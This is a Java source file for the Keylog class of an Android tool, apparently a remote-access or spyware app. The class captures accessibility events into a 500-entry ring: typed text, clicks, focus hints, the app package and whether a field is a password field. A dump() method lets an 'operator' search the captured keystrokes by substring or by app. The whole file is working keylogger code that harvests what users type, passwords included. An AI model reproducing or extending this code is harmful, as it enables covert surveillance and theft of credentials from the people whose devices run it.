package com.zaka.nexus.keylog;

import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.ArrayDeque;
import java.util.ArrayList;
import java.util.Iterator;
import java.util.List;

/**
 * In-memory ring of the last {@value #CAP} accessibility events.
 *
 * Nothing is written to disk and nothing is pushed unless an operator is
 * actively streaming; the buffer exists so a session can be pulled on demand.
 */
public final class Keylog {

    public static final int CAP = 500;

    private static final ArrayDeque<JSONObject> RING = new ArrayDeque<>(CAP);

    public static volatile boolean enabled = true;

    private Keylog() {
    }

    public static void record(AccessibilityEvent e, CharSequence pkg, CharSequence cls) {
        if (!enabled || e == null) return;
        try {
            JSONObject o = new JSONObject();
            o.put("ts", System.currentTimeMillis());
            o.put("type", typeName(e.getEventType()));
            o.put("pkg", pkg == null ? "" : pkg.toString());
            o.put("cls", cls == null ? "" : cls.toString());

            CharSequence text = null;
            if (e.getText() != null && e.getText().size() > 0) {
                text = e.getText().get(0);
            }
            if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
                o.put("kind", "text");
                o.put("text", text == null ? "" : text.toString());
                o.put("from", e.getFromIndex());
                o.put("added", e.getAddedCount());
                o.put("removed", e.getRemovedCount());
            } else if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_FOCUSED) {
                o.put("kind", "focus");
                o.put("text", text == null ? "" : text.toString());
                o.put("hint", e.getContentDescription() == null ? "" : e.getContentDescription().toString());
            } else if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_CLICKED) {
                o.put("kind", "click");
                o.put("text", text == null ? "" : text.toString());
            } else if (e.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                o.put("kind", "window");
            } else if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_SCROLLED) {
                o.put("kind", "scroll");
            } else {
                o.put("kind", "other");
                if (text != null) o.put("text", text.toString());
            }

            if (e.getContentDescription() != null) {
                o.put("desc", e.getContentDescription().toString());
            }
            o.put("password", e.isPassword());

            push(o);
        } catch (Throwable ignored) {
        }
    }

    /** Enrich the newest entry with the focused node's hint/class (best effort). */
    public static void attachFocus(AccessibilityNodeInfo node) {
        if (node == null) return;
        synchronized (RING) {
            JSONObject last = RING.peekLast();
            if (last == null) return;
            try {
                if (node.isEditable()) last.put("editable", true);
                if (node.isPassword()) last.put("password", true);
                CharSequence hint = node.getHintText();
                if (hint != null) last.put("hint", hint.toString());
            } catch (Throwable ignored) {
            }
        }
    }

    private static void push(JSONObject o) {
        synchronized (RING) {
            RING.addLast(o);
            while (RING.size() > CAP) RING.removeFirst();
        }
    }

    public static void clear() {
        synchronized (RING) {
            RING.clear();
        }
    }

    public static int size() {
        synchronized (RING) {
            return RING.size();
        }
    }

    /**
     * @param limit  max entries (newest last)
     * @param query  case-insensitive substring filter over text/desc/pkg, may be null
     */
    public static JSONArray dump(int limit, String query, String pkgFilter) {
        List<JSONObject> copy;
        synchronized (RING) {
            copy = new ArrayList<>(RING);
        }
        String q = query == null ? "" : query.toLowerCase();
        JSONArray out = new JSONArray();
        int n = 0;
        for (Iterator<JSONObject> it = copy.iterator(); it.hasNext(); ) {
            JSONObject o = it.next();
            if (pkgFilter != null && !pkgFilter.isEmpty()
                    && !o.optString("pkg").contains(pkgFilter)) continue;
            if (!q.isEmpty()) {
                String hay = (o.optString("text") + " " + o.optString("desc") + " "
                        + o.optString("pkg") + " " + o.optString("hint")).toLowerCase();
                if (!hay.contains(q)) continue;
            }
            out.put(o);
            if (limit > 0 && ++n >= limit) break;
        }
        return out;
    }

    private static String typeName(int type) {
        switch (type) {
            case AccessibilityEvent.TYPE_VIEW_CLICKED:
                return "click";
            case AccessibilityEvent.TYPE_VIEW_LONG_CLICKED:
                return "long_click";
            case AccessibilityEvent.TYPE_VIEW_FOCUSED:
                return "focus";
            case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED:
                return "text";
            case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED:
                return "window";
            case AccessibilityEvent.TYPE_VIEW_SCROLLED:
                return "scroll";
            case AccessibilityEvent.TYPE_VIEW_SELECTED:
                return "select";
            case AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED:
                return "notification";
            default:
                return "type_" + type;
        }
    }
}
